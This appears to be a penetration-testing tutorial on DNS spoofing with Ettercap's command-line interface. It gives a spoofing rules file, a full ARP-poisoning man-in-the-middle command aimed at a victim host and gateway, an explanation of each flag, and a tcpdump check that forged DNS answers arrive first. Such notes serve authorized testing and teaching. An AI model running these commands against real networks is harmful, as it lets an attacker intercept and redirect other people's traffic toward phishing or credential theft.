# DNS Spoofing — Ettercap CLI Method

CLI is scriptable, faster to repeat, and is the method expected in professional reporting.

## Rules file

Same as the GUI method — edit `/etc/ettercap/etter.dns` before running:

```
example.com      A   192.168.1.50
*.example.com    A   192.168.1.50
```

## Command

```bash
sudo ettercap -T -q -i eth0 -M arp:remote /192.168.1.10// /192.168.1.1// -P dns_spoof
```

## Flag-by-flag breakdown

| Flag | Meaning |
|---|---|
| `-T` | Text-based (ncurses-free) interface, suitable for terminal/scripted use. |
| `-q` | Quiet mode; suppresses printing of every captured packet payload, keeping output readable. |
| `-i eth0` | Interface to sniff on. Must match the interface on the attacker's side of the LAN. |
| `-M arp:remote` | MITM method: ARP poisoning. The `remote` modifier is required when you also want to intercept traffic that is routed *through* the gateway (not just traffic between the two targets), which is necessary for the victim's internet-bound DNS queries to pass through you. |
| `/192.168.1.10//` | Target 1: the victim. The empty fields after the double slash mean "any MAC, any port" — you are targeting by IP only. |
| `/192.168.1.1//` | Target 2: the gateway. |
| `-P dns_spoof` | Load the `dns_spoof` plugin at startup (equivalent to activating it manually in the GUI). Reads the same `/etc/ettercap/etter.dns` rules file. |

## Useful companion flags

- `-w capture.pcap` — Write all sniffed traffic to a pcap file for later analysis in Wireshark.
- `-L logfile` — Log Ettercap's own output (including spoof hits) to a file, separate from the pcap.

## Verifying the spoof worked

From the attacker machine, in a separate terminal:

```bash
sudo tcpdump -i eth0 port 53
```

Confirm you see the victim's query followed by your forged response, and that it precedes the real server's reply.
